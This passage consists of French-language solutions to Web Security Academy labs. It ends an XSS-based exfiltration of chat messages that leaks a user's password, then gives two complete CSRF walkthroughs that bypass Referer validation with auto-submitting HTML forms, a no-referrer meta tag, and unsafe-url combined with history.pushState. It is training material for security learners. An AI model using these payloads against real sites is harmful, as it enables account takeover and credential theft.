    document.location = "https://cms-<lab-id>.web-security-academy.net/login?username=<URL-ENCODED-SCRIPT>&password=x";
</script>
```

7. `Store`, `Deliver exploit to victim`, puis consulter `/log` sur l'exploit server. Les messages exfiltrés apparaissent comme des requêtes `GET /exfil?d=...` depuis l'IP de la victime. URL-décoder la valeur de `d` pour obtenir des objets JSON du type `{"user":"Hal Pline","content":"No problem carlos, it's <password>"}`.

8. Login `carlos:<password>` sur `https://<lab-id>.web-security-academy.net/login`. Le lab bascule à Solved après visite authentifiée de `/my-account?id=carlos`.

### Lab: CSRF where Referer validation depends on header being present
This lab's email change functionality is vulnerable to CSRF. It attempts to block cross domain requests but has an insecure fallback.

To solve the lab, use your exploit server to host an HTML page that uses a CSRF attack to change the viewer's email address.

You can log in to your own account using the following credentials: `wiener:peter`
#### Solution
1. Login `wiener:peter`. Capturer la requête `POST /my-account/change-email` depuis l'UI. Observer dans Burp : cookie `session` en `SameSite=None`, pas de token CSRF dans le body (seulement `email`).

2. Caractériser la validation du Referer en Repeater avec le cookie wiener :
   ```http
   POST /my-account/change-email
   Cookie: session=<wiener>
   Referer: https://evil.net/foo

   email=sanity@foo.net
   ```
   - Referer qui ne commence pas par l'origine du lab : `400 "Invalid referer header"`.
   - Referer supprimé entièrement : `302 Location: /my-account?id=wiener`, email changé.
   La validation ne s'applique que si le header est présent. L'absence totale est acceptée.

3. Dans l'exploit, forcer le navigateur à ne pas envoyer de Referer. `<meta name="referrer" content="no-referrer">` dans le `<head>` suffit : toutes les requêtes émises par la page ne porteront aucun Referer.

4. Exploit HTML à déposer sur l'exploit server (`responseBody`) :
   ```html
   <html>
   <head>
       <meta name="referrer" content="no-referrer">
   </head>
   <body>
       <form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="POST">
           <input type="hidden" name="email" value="pwned@attacker-exploit.net">
       </form>
       <script>document.forms[0].submit();</script>
   </body>
   </html>
   ```

5. Exploit server : `Store`, `View exploit` pour auto-test (email wiener change), remettre un email différent, puis `Deliver exploit to victim`. Le POST cross-site du bot admin part avec le cookie session (SameSite=None l'autorise) et sans Referer : le serveur n'a aucun motif de rejet, email admin changé, lab validé.

### Lab: CSRF with broken Referer validation
This lab's email change functionality is vulnerable to CSRF. It attempts to detect and block cross domain requests, but the detection mechanism can be bypassed.

To solve the lab, use your exploit server to host an HTML page that uses a CSRF attack to change the viewer's email address.

You can log in to your own account using the following credentials: `wiener:peter`
#### Solution
1. Login `wiener:peter`. Observer dans Burp : cookie `session` en `SameSite=None`. Attention : même `POST /login` exige un Referer qui contient le lab domain, sinon `400 "Invalid referer header"`. En Repeater, ajouter `Referer: https://<lab-id>.web-security-academy.net/login` pour pouvoir compléter la session.

2. Caractériser la validation du Referer sur `POST /my-account/change-email`, en Repeater avec le cookie wiener :
   - `Referer: https://evil.net/foo` : `400 "Invalid referer header"`.
   - Referer supprimé : `400 "Invalid referer header"` (contrairement au lab précédent, l'absence est aussi rejetée).
   - `Referer: https://evil.net/?<lab-id>.web-security-academy.net` : `302 Location: /my-account?id=wiener`, email changé.
   La validation est bancale : `if lab_domain in referer`, sans regarder si c'est bien l'origine. On fait passer le lab-id en query string d'un autre domaine.

3. Faire porter au navigateur de la victime un Referer qui contient le lab-id. Deux obstacles :
   - La Referrer Policy par défaut des navigateurs modernes sur une requête cross-origin est `strict-origin-when-cross-origin` : seul le scheme+host+port est envoyé, pas le path ni la query. Il faut forcer `unsafe-url` pour que le Referer complet soit transmis.
   - L'URL de l'exploit (`/exploit` sur l'exploit server) ne contient pas le lab-id. On utilise `history.pushState()` pour modifier l'URL affichée du document avant le submit, afin que le Referer transmis contienne la chaîne `/?<lab-id>...web-security-academy.net`.

4. Exploit HTML à déposer sur l'exploit server (`responseBody`) :
   ```html
   <html>
   <head>
       <meta name="referrer" content="unsafe-url">
   </head>
   <body>
       <script>
           history.pushState("", "", "/?<lab-id>.web-security-academy.net");
       </script>
       <form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="POST">
           <input type="hidden" name="email" value="pwned@attacker-exploit.net">
       </form>
       <script>
           document.forms[0].submit();
       </script>
   </body>
   </html>
   ```

5. Exploit server : `Store`, `View exploit` pour auto-test (email wiener change), puis `Deliver exploit to victim`.


